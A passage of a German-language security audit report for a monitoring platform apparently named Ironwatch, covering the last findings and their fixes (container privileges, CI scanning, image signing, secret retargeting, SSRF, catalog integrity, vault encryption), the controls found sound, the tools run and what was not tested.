| N4 | Container ohne `no-new-privileges` und Capabilities. | behoben: `no-new-privileges` für alle eigenen und Standard-Dienste. `cap_drop: ALL` für Core und Gateway (Gateway nur mit `NET_BIND_SERVICE`). Wazuh ausgenommen. |
| N5 | Keine Schwachstellen-Scans in der CI. | behoben: `govulncheck`, `npm audit --audit-level=high`, Trivy für beide Images (fixbare HIGH/CRITICAL). |
| N6 | CI-Actions per Tag statt Commit-SHA eingebunden; Images nicht signiert (SBOM wird erzeugt). | behoben (#77): alle Actions per Commit-SHA (Tag im Kommentar), Dependabot schlägt Updates wöchentlich vor. Release-Images schlüssellos mit cosign signiert (GitHub-OIDC-Identität von `release.yml`) und mit Build-Provenance (`attest-build-provenance`, nur solange das Repository öffentlich ist), beides per Digest. Prüfanleitung: Betrieb → Images verifizieren. |
| N7 | Gespeicherte Geheimnisse lassen sich auf ein neues Ziel umlenken: Ein Admin ändert Host oder URL von SMTP, LDAP oder einer Instanz und lässt das Passwort leer, dann geht das gespeicherte Passwort an das neue Ziel. *Test* mit `id` lädt Geheimnisse sogar in eine andere Erweiterung. Relevant bei gestohlener Admin-Sitzung. | behoben (#76): Ändert sich das Ziel (SMTP-Host/-Port/-Verschlüsselung, ntfy-Server, Webhook-URL, LDAP-URL/StartTLS/CA, OIDC-Issuer, Geräteadresse/Collector/Mandant, URL- und SNMP-Ziel-Einstellungen, TLS-Prüfung, Collector oder Mandant einer Instanz, Mandant eines Profils), muss das gespeicherte Geheimnis neu eingegeben werden (400 `secret_required`). *Test* mit `id` verlangt dieselbe Erweiterung (400 `instance_mismatch`) und dieselben Ziele (`TestChannelRetargeting`, `TestDeviceAndProfileRetargeting`, `TestLDAPRetargeting`, `TestExtensionsAPI`, `TestOIDC`). |
| N8 | SSRF aus dem Core über Benachrichtigungskanäle (Webhook, ntfy; Admin). Der ntfy-Test gibt 512 Byte der Antwort zurück. | behoben (#71): Webhook, ntfy und E-Mail laufen über dieselbe Prüfung beim Verbindungsaufbau wie Pakete; Fehler zeigen nur den HTTP-Status (`TestGuardedChannels`). |
| N9 | Katalog: `http://` erlaubt, Dateien dürfen auf anderen Hosts liegen, keine Prüfsummen. Der Standardkatalog folgt dem `main`-Branch. | behoben (#74): Katalog nur über `https://` (auch Weiterleitungen), Dateien nur vom Host des Katalogs, `sha256` je Eintrag Pflicht und geprüft; der Standardkatalog folgt dem Release-Tag der laufenden Version (`TestCatalogIntegrity`, `TestDefaultCatalogFollowsRelease`). Der Index selbst ist nicht signiert (#14). |
| N10 | Der Tresor bindet Chiffrate nicht an Tabelle und Zeile (keine AAD). Mit Schreibzugriff auf die DB lassen sich Geheimnisse zwischen Datensätzen vertauschen. Keine Schlüsselrotation. | behoben (#76): Neue Chiffrate (Format v2) sind über AAD an Tabelle und Zeilen-ID bzw. Settings-Schlüssel gebunden; alte werden weiter gelesen und beim nächsten Speichern bzw. von der Rotation neu versiegelt. `ironwatch-core rotate-settings-key` verschlüsselt alle Werte in einer Transaktion mit neuem Schlüssel und ist nach Abbruch wiederholbar (`TestAADBindsRecord`, `TestVaultBindsSecretsToRows`, `TestRotateSettingsKey*`). |
| N11 | Webhook-URLs (Slack, Teams und Discord tragen das Token im Pfad) liegen unverschlüsselt in der DB und werden Admins unmaskiert angezeigt. Das Audit-Log enthält die Ziel-URL von HTTP-Checks, die `user:pass@` enthalten kann. | behoben (#76): Die Webhook-URL ist Teil des versiegelten Geheimnisses; die Oberfläche sieht nur Schema und Host. Bestehende Kanäle werden beim Start migriert (`TestWebhookURLMigration`). Das Audit-Log entfernt Benutzerinfo, Query und Fragment aus allen URLs; Migration 0025 bereinigt alte Einträge (`TestAuditRedactsURLs`). |
| N12 | Widerrufene Agent-Tokens gelten für `/ingest` noch bis zu 30 s (Cache). LDAP erlaubt `ldap://` ohne StartTLS. Der Tenant-Slug `platform` ist nicht reserviert (nicht im Detail geprüft). | Hinweis |
| N13 | HSTS gehört an den TLS-terminierenden Proxy (HAProxy), nicht an das Gateway auf Port 80. | Doku |

---

## 3. Geprüft und in Ordnung

**Anmeldung und Sitzungen:**

- Zufällige Sitzungstokens mit 256 Bit; in der DB nur SHA-256.
- Gleitender Ablauf mit Höchstalter.
- `HttpOnly` und `SameSite=Strict`.
- Abmelden aller anderen Sitzungen bei Passwortwechsel, 2FA-Aktivierung, Sperren und Rollenwechsel.
- bcrypt (Kosten 12) und Dummy-Vergleich gegen das Erraten von Benutzernamen.

**CSRF:**

- Pflicht-Header `X-Requested-With: ironwatch` für alle nicht lesenden Methoden.
- Zusammen mit `SameSite=Strict` und fehlendem CORS ausreichend.
- Ausnahmen gelten nur für interne Routen, die das Gateway nicht weiterleitet.

**2FA (TOTP):**

- Geheimnis im Tresor.
- Zeitschritte werden verbraucht (kein Wiederverwenden eines Codes).
- Recovery-Codes nur als Hash.
- Ausstehende Anmeldung als eigene, kurzlebige Sitzung.
- Bremse je Client und je Konto.
- Änderungen nur mit Passwort und Code.

**OIDC:**

- Authorization Code Flow mit PKCE, `state` (Vergleich in konstanter Zeit) und `nonce`.
- Prüfung des ID-Tokens.
- UserInfo nur bei passendem `sub`.
- Keine Übernahme bestehender lokaler Konten über gleiche Namen (`account_exists`).

**LDAP:**

- Filterwerte werden mit `ldap.EscapeFilter` maskiert.
- Leere Passwörter werden abgelehnt (kein „unauthenticated bind“).
- TLS-Prüfung mit optionaler eigener CA; Mindestversion TLS 1.2.

**Rollen:**

- Jede Route in `server.go` ist mit einer Zugriffsstufe registriert.
- Geräte, Profile, Erweiterungen, Kanäle, Benutzer und Mandanten sind nur für Admins.
- `operator` darf nur quittieren und Wartungen anlegen, beides mandantengeprüft.

**Mandantentrennung in den Ansichten:**

- Metriken über `extra_filters` mit Mandanten-Matcher; greift auch für PromQL aus Erweiterungen.
- Logs über einen vorangestellten LogsQL-Filter. Alle Benutzereingaben im Suchfeld werden mit `strconv.Quote`
  gequotet; Feldnamen sind auf Bezeichner beschränkt.
- Kontext-Logs mit geprüfter Stream-ID.
- Alarme, Hosts, Hostdetails, Wartungen und gespeicherte Suchen (je Benutzer) werden gefiltert.

**Geheimnisse:**

- Tresor mit AES-256-GCM und zufälliger Nonce; Chiffrate per AAD an Tabelle und Zeile gebunden (#76).
- Schlüsselrotation mit `ironwatch-core rotate-settings-key` (#76).
- Schlüsseldatei `0400`, gehört dem Core-Benutzer.
- Geheime Felder haben `json:"-"`, oder es werden nur `hasSecret`/`passwordSet` ausgegeben.
- Das Audit-Log protokolliert nur, *dass* ein Geheimnis geändert wurde.
- Das Anzeigen der Wazuh- und ntfy-Zugangsdaten wird protokolliert.

**Agent-Konfiguration:**

- Alle Werte gehen über `strconv.Quote` in die Alloy-Konfiguration: Namen, Pfade, Regexe, DSNs, Labels.
- Bezeichner und benannte Gruppen werden vorher geprüft.
- Kein Ausbruch aus Zeichenketten.

**Ingest:**

- Tokens als Hash; das zentrale Token wird in konstanter Zeit verglichen.
- Der Mandant wird vom Gateway erzwungen (`extra_label`/`extra_fields` überschreiben); der Query-String wird
  ersetzt.
- `/metrics` und `/internal/ingest-auth` des Core sind von außen nicht erreichbar.

**Installer (Linux):**

- Token, Standort und Namen werden per Regex geprüft.
- Token-Datei `0640 root:alloy`; Collector- und Watchdog-Token `0600`.
- apt-Quellen mit `signed-by`.
- Watchdog mit `DynamicUser` und `LoadCredential`.

**Erweiterungen:**

- Manifest ≤ 256 KB, unbekannte Felder abgelehnt.
- IDs, Schlüssel und Metriken per Regex geprüft; kein Path Traversal.
- RE2-Regexe ohne katastrophales Backtracking.
- Keine Weiterleitungen, Antworten ≤ 4 MB.
- TLS-Prüfung standardmäßig an.
- Jobs und Ergebnisse von Collectors nach Mandant und Collector getrennt.

**Branding:** SVG wird mit eigener CSP (`sandbox`) und `nosniff` ausgeliefert.

**Container:**

- Core distroless als `nonroot`.
- VictoriaMetrics und VictoriaLogs nur an `127.0.0.1`.
- Core ohne veröffentlichten Port.

---

## 4. Werkzeuge und Prüfungen

| Werkzeug | Ergebnis |
|---|---|
| `go vet ./...` | sauber |
| `govulncheck` (v1.10.0) | 2 Schwachstellen der Standardbibliothek (M3), behoben durch Go 1.27.4. In den Modulen keine erreichbaren Schwachstellen. |
| `npm audit` | 0 Schwachstellen |
| Trivy 0.76.2 | Core-Image sauber. Gateway nach Caddy 2.11.9 sauber bis auf einen dokumentierten Eintrag. Fremd-Images: M11. |
| `go test ./...` mit PostgreSQL | alle Tests grün, einschließlich der neuen |
| `caddy validate` | gültig; `IRONWATCH_TRUSTED_PROXIES` mit mehreren Netzen geprüft |
| Gateway-Image gebaut und laufend geprüft | Client-Adresse, Entfernen der Header, CSP ohne Verstöße im Browser, Start mit `cap_drop: ALL` und `no-new-privileges` |
| Compose-Stack mit der Härtung gebaut und gestartet | siehe Abschnitt 5 |

## 5. Was nicht geprüft wurde

- Kein Penetrationstest gegen die Produktivinstanz; kein Server wurde berührt.
- Die Wazuh-Images selbst und ihre Standardkonfiguration nur, soweit Ironwatch sie einbindet.
- Die Web-Oberfläche nur stichprobenartig: React maskiert, kein `dangerouslySetInnerHTML`, keine Inline-Skripte.
- Vollständige Prüfung der Alarm-Engine auf mandantenübergreifende Benachrichtigungen.
- Der Windows-Installer wurde nur geparst und die ACL-Logik einzeln getestet, nicht als ganze Installation.
